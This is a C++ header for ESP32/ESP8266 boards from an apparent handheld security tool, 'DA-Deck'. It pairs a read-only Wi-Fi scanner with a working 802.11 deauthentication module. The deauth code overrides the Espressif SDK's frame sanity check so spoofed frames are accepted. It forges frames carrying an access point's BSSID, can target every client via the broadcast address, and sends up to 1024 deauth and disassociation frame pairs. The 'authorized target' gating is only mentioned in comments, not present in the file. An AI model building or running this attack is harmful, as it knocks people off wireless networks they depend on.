#pragma once

#include <Arduino.h>
#include <ArduinoJson.h>

#if defined(ESP32)
  #include <WiFi.h>
  #include <esp_wifi.h>
#elif defined(ESP8266)
  #include <ESP8266WiFi.h>
extern "C" {
  #include "user_interface.h"
}
#endif

#if defined(ESP32)
// Override the Espressif SDK weak sanity check so esp_wifi_80211_tx() accepts raw
// 802.11 management (deauth/disassoc) frames whose source MAC is not the device's own
// (F-50 Phase 6). This is the standard approach used by ESP32 raw-frame injection projects.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
  (void)arg;
  (void)arg2;
  (void)arg3;
  return 0;
}
#endif

// 2.4 GHz Wi-Fi telemetry survey + active 802.11 deauthentication module for DA-Deck
// ESP32 / ESP32-C6 / ESP8266 (F-50). Scanning is read-only; deauthentication is an active,
// confirmation-gated (validated in Go) dual-use capability.
class DeckWirelessModule {
public:
  void scanWifi(JsonArray outAps) {
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(60);

    int count = WiFi.scanNetworks(false, true); // include hidden SSIDs
    for (int i = 0; i < count && i < 40; i++) {
      JsonObject ap = outAps.add<JsonObject>();
      ap["bssid"] = WiFi.BSSIDstr(i);
      ap["ssid"] = WiFi.SSID(i);
      ap["channel"] = WiFi.channel(i);
      ap["band"] = "2.4 GHz";
      ap["rssi"] = WiFi.RSSI(i);
      ap["security"] = authModeToString(WiFi.encryptionType(i));
      ap["pmf"] = "Unknown";
    }
    WiFi.scanDelete();
  }

  // Transmit raw 802.11 deauthentication frames against an authorized target (F-50 Phase 6).
  // bssidStr / clientStr are "AA:BB:CC:DD:EE:FF"; a broadcast client (FF:FF:FF:FF:FF:FF)
  // targets every associated station. Returns the number of frames sent, or -1 on bad input.
  int deauth(const String& bssidStr, const String& clientStr, int channel, int count, int reason) {
    uint8_t bssid[6];
    uint8_t client[6];
    if (!parseMac(bssidStr, bssid) || !parseMac(clientStr, client)) return -1;
    if (channel < 1 || channel > 14) return -1;
    if (count < 1) count = 1;
    if (count > 1024) count = 1024;

    WiFi.mode(WIFI_STA);
    WiFi.disconnect();
    delay(10);
    setChannel(channel);

    // 802.11 deauthentication management frame (24-byte header + 2-byte reason code).
    uint8_t frame[26] = {
      0xC0, 0x00,             // frame control: type management / subtype deauthentication
      0x00, 0x00,             // duration
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // addr1: destination (client / broadcast)
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // addr2: source (AP BSSID)
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // addr3: BSSID
      0x00, 0x00,             // sequence control
      0x07, 0x00              // reason code (little-endian)
    };
    memcpy(&frame[4], client, 6);
    memcpy(&frame[10], bssid, 6);
    memcpy(&frame[16], bssid, 6);
    frame[24] = (uint8_t)(reason & 0xFF);
    frame[25] = (uint8_t)((reason >> 8) & 0xFF);

    // Disassociation frame (subtype 0xA0) interleaved for robustness.
    uint8_t disassoc[26];
    memcpy(disassoc, frame, sizeof(frame));
    disassoc[0] = 0xA0;

    int sent = 0;
    for (int i = 0; i < count; i++) {
      if (txFrame(frame, sizeof(frame))) sent++;
      if (txFrame(disassoc, sizeof(disassoc))) sent++;
      delay(1);
    }
    return sent;
  }

private:
  static bool txFrame(uint8_t* frame, int len) {
#if defined(ESP32)
    return esp_wifi_80211_tx(WIFI_IF_STA, frame, len, false) == ESP_OK;
#elif defined(ESP8266)
    return wifi_send_pkt_freedom(frame, len, false) == 0;
#else
    (void)frame;
    (void)len;
    return false;
#endif
  }

  static void setChannel(int ch) {
#if defined(ESP32)
    esp_wifi_set_channel((uint8_t)ch, WIFI_SECOND_CHAN_NONE);
#elif defined(ESP8266)
    wifi_set_channel((uint8_t)ch);
#else
    (void)ch;
#endif
  }

  static bool parseMac(const String& s, uint8_t out[6]) {
    unsigned int vals[6];
    if (sscanf(s.c_str(), "%x:%x:%x:%x:%x:%x",
               &vals[0], &vals[1], &vals[2], &vals[3], &vals[4], &vals[5]) != 6) {
      return false;
    }
    for (int i = 0; i < 6; i++) {
      out[i] = (uint8_t)(vals[i] & 0xFF);
    }
    return true;
  }

  static const char* authModeToString(int enc) {
#if defined(ESP32)
    switch (enc) {
      case WIFI_AUTH_OPEN:
        return "OPEN";
      case WIFI_AUTH_WEP:
        return "WEP";
      case WIFI_AUTH_WPA_PSK:
        return "WPA";
      case WIFI_AUTH_WPA2_PSK:
        return "WPA2-PSK";
      case WIFI_AUTH_WPA_WPA2_PSK:
        return "WPA2-PSK";
      case WIFI_AUTH_WPA2_ENTERPRISE:
        return "WPA2-EAP";
      case WIFI_AUTH_WPA3_PSK:
        return "WPA3-SAE";
      case WIFI_AUTH_WPA2_WPA3_PSK:
        return "WPA2/WPA3";
      default:
        return "WPA2-PSK";
    }
#else
    if (enc == ENC_TYPE_NONE) return "OPEN";
    if (enc == ENC_TYPE_WEP) return "WEP";
    if (enc == ENC_TYPE_TKIP) return "WPA";
    return "WPA2-PSK";
#endif
  }
};
